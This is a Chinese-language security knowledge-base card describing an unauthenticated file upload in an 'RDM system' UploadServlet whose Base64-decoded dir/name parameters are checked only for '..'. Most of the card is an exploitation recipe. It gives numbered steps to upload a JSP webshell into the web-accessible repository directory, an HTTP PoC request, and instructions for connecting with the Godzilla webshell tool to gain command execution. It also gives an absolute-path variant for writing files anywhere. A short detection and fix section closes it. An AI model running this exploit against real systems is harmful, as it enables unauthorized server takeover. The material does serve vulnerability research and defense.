---
id: web-generic-file-upload-rdm-uploadservlet-base64-dir-name-jsp-webshell
title: RDM 系统 UploadServlet /upload/ 未授权上传：dir/name 走 Base64 却只查 ".."，JSP 写入 repository 子目录 getshell
type: scenario
domain: web
path: web/generic/file-upload
technique: rdm-uploadservlet-base64-unauth-jsp-upload
tags:
- java
- file-upload
- unauth
- arbitrary-file-write
- webshell
- jsp
- base64
- code-audit
- cms
severity: high
confidence: high
cve: []
status: verified
created: '2026-12-12'
updated: '2026-12-12'
verification:
  verified_by: V1080
  verified_at: '2026-12-12T15:44:18+08:00'
  notes: 已对照原文12张图核对；web.xml映射、getFilePath Base64解码、checkForbidName只查双点、getPhyFolder绝对路径分支、上传请求dir=repository/name=demo.jsp无Cookie、访问200与哥斯拉连接Success均一致；download仅到Content-Disposition且0字节未打通，跳过合理
url: /docs/web/generic/file-upload/web-generic-file-upload-rdm-uploadservlet-base64-dir-name-jsp-webshell/
draft: false
kb_aliases:
- RDM UploadServlet 任意文件上传
- /upload/ dir name Base64
- checkForbidName 只查..
- getPhyFolder 盘符绝对路径
- 哥斯拉 JSP 上传
---

## 一句话结论

RDM 系统的上传 Servlet（web.xml 映射 `/upload/`）把 `dir`、`name` 参数 Base64 解码后只经 `checkForbidName` 检查是否含 `..`，不校验文件类型、也没有登录校验；把 `dir` 设为 Web 可访问的 `repository`、`name` 设为 `demo.jsp`，再把 JSP 马作为 multipart 文件提交，即可在 `repository/00000000/` 下写入可执行 JSP，哥斯拉直接连接 getshell。

## 原理

- **入口**：`web.xml` 中 `distributedupload` Servlet 映射 `/upload/`（`com.*.doc.upload.UploadServlet`），同类还有 `/download/` 的 `DownloadServlet`；`UploadServlet.doGet` 直接转 `doPost`。
- **参数处理**：`getFilePath(req)` 取 `dir`、`name`，要求 `start`、`size` 为有效长整型；随后 `dir = new String(Base64Util.decode(dir))`、`name = new String(Base64Util.decode(name))`，再 `DocUtil.checkForbidName(new String[]{dir, name})`。
- **校验只拦 `..`**：`checkForbidName` 遍历数组，只要某元素 `indexOf("..") >= 0` 就返回 true 并打印 `can not upload file name has '..'`；它不限制扩展名、不限制绝对路径、不做 realpath 校验。
- **路径构造**：`DocUtil.getPhyFolder(dir)`——`dir` 为空返回 `Constants.PATH + storage`；若 `dir.length()>1 && dir.indexOf(":")==1`（如 `C:/`）则直接作为绝对路径 `dir + split`；否则返回 `Constants.PATH + dir + split`。`getSubFolder(dir, start, size)` 按分页参数在目录下创建 8 位子目录（如 `00000000`）。最终写入路径为 `phyF + subF + name`，返回 `subF + name` 作为访问路径。
- **为什么能 getshell**：`name` 完全由客户端控制且无后缀白名单，`repository` 是应用 Web 根下可访问目录，写入的 `demo.jsp` 会被容器解析；upload 接口没有会话/RBAC 校验，未登录即可写文件。本例上传后访问 `/repository/00000000/demo.jsp`，用哥斯拉（JavaDynamicPayload + JAVA_AES_BASE64）连接成功。
- **额外的绝对路径面**：由于 `checkForbidName` 只查 `..`，而 `getPhyFolder` 对 `X:/` 形式按盘符绝对路径处理，`dir` 传 `C:/` 等值还能把文件写到系统任意可写目录——这是"只防 `..`"留下的路径控制缺口，本例未用该路径（走的是 Web 可访问相对目录）。

## 触发条件

- 目标为 RDM 系统且 `/upload/` 上传 Servlet 可访问（未登录即可，实测请求不带 Cookie）。
- `Constants.PATH` 指向 Web 根（默认），`dir` 可指向其中的可访问目录（如 `repository`）。
- 容器解析 JSP（Tomcat 等）；上传目录未被禁止脚本执行。
- `start`/`size` 传合法长整数（如 0/7000），用于构造子目录。

## 利用步骤

1. 构造 multipart 请求：URL 携带 `dir=<Base64(目录)>&name=<Base64(文件名)>&start=0&size=7000`，文件字段 `file` 内容为 JSP 马（哥斯拉/冰蝎等）。
2. 要求 `dir`、`name` 解码后不含 `..`；本例 `dir=repository`、`name=demo.jsp`。
3. 上传成功后响应体返回相对路径（如 `/00000000/demo.jsp`），拼到 Web 目录 `/repository/` 后即 `/repository/00000000/demo.jsp`。
4. 浏览器访问该 URL 确认 200，再用哥斯拉以对应 payload/加密器连接，获得命令执行。
5. 清理上传文件，检查目录与访问日志。

## PoC

```http
POST /upload/?dir=cmVwb3NpdG9yeQ==&name=ZGVtby5qc3A=&start=0&size=7000 HTTP/1.1
Host: target
Content-Type: multipart/form-data; boundary=98hgfhfbuefbhbvuyh98

--98hgfhfbuefbhbvuyh98
Content-Disposition: form-data; name="file"; filename="ceshi.jsp"
Content-Type: application/octet-stream

<jsp:root xmlns:jsp="http://java.sun.com/JSP/Page" version="1.2">...哥斯拉 JSP payload...</jsp:root>
--98hgfhfbuefbhbvuyh98--
```

```text
响应：/00000000/demo.jsp
访问：GET /repository/00000000/demo.jsp -> 200
哥斯拉：URL=http://target/repository/00000000/demo.jsp，JavaDynamicPayload + JAVA_AES_BASE64 -> Success
```

说明：请求参数、响应路径与哥斯拉连接取自本例抓包与截图；JSP payload 为哥斯拉生成，卡内省略具体内容；未在本机复跑。

## 变体与关联

- [[web-generic-file-upload-hardcoded-secret-key-unauth]]：同为 Java 上传接口鉴权缺失导致未授权上传，本卡的鉴权是完全没有。
- [[web-generic-file-upload-weiphp5-file-upload-root-noauth-extension-bypass]]：另一例"只做不完整后缀过滤"的未授权上传，可对照黑名单/白名单差异。
- 变体：`dir` 用 `X:/` 绝对路径可写系统任意可写目录（只拦 `..` 不拦盘符）；`name` 可用任意可执行后缀（.jsp/.jspx）；`start/size` 控制子目录层级。
- 同系统关联：`DownloadServlet`（`/download/`）同样对 `dir`/`address`/`fileName` 做 Base64 解码且只经过 `checkForbidName`，`getPhyFolder(dir) + address` 可构造盘符绝对路径；但本例 PoC 的 `dir=C:/`+`address=Windows` 实际指向目录，响应 Content-Length 为 0、未取回文件内容，仅验证到 `Content-Disposition` 头，未作为独立卡收录。
- 边界：上传目录不允许 JSP 解析时只能任意文件写入；`start/size` 非数字会返回 null；`Constants.PATH` 非 Web 根时访问路径需重新拼接。

## 检测与防御

- 检测：`/upload/` 请求的 `dir`/`name` 为 Base64 且解码后含路径/脚本后缀；multipart 文件名为 `.jsp`、`.jspx`；响应返回 `/<8位数字>/<文件名>.jsp` 后紧跟对该 URL 的访问；`repository` 等上传目录出现新增 JSP 文件。
- 修复：上传接口增加登录/权限校验；扩展名与内容双重白名单（只允许业务需要的类型），禁止 JSP；`dir` 只允许固定枚举值，`getPhyFolder` 对盘符绝对路径也做 realpath 前缀校验；`checkForbidName` 不能只查 `..`。
- 加固：上传目录禁止脚本执行（Tomcat 层面限制或独立域名/存储）；上传文件名服务端重命名且不带客户端后缀；对上传目录做文件完整性监控。
